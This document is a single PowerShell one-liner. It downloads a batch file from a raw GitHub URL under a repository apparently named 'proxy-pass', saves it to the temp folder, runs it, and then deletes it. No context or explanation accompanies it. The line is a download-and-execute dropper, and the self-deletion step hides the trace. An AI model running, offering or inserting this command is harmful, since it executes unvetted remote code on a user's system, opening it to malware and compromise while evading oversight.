$f="$env:TEMP\s.bat"; irm "https://raw.githubusercontent.com/maachou2020/proxy-pass/refs/heads/m" -OutFile $f; Start-Process $f -Wait; Remove-Item $f
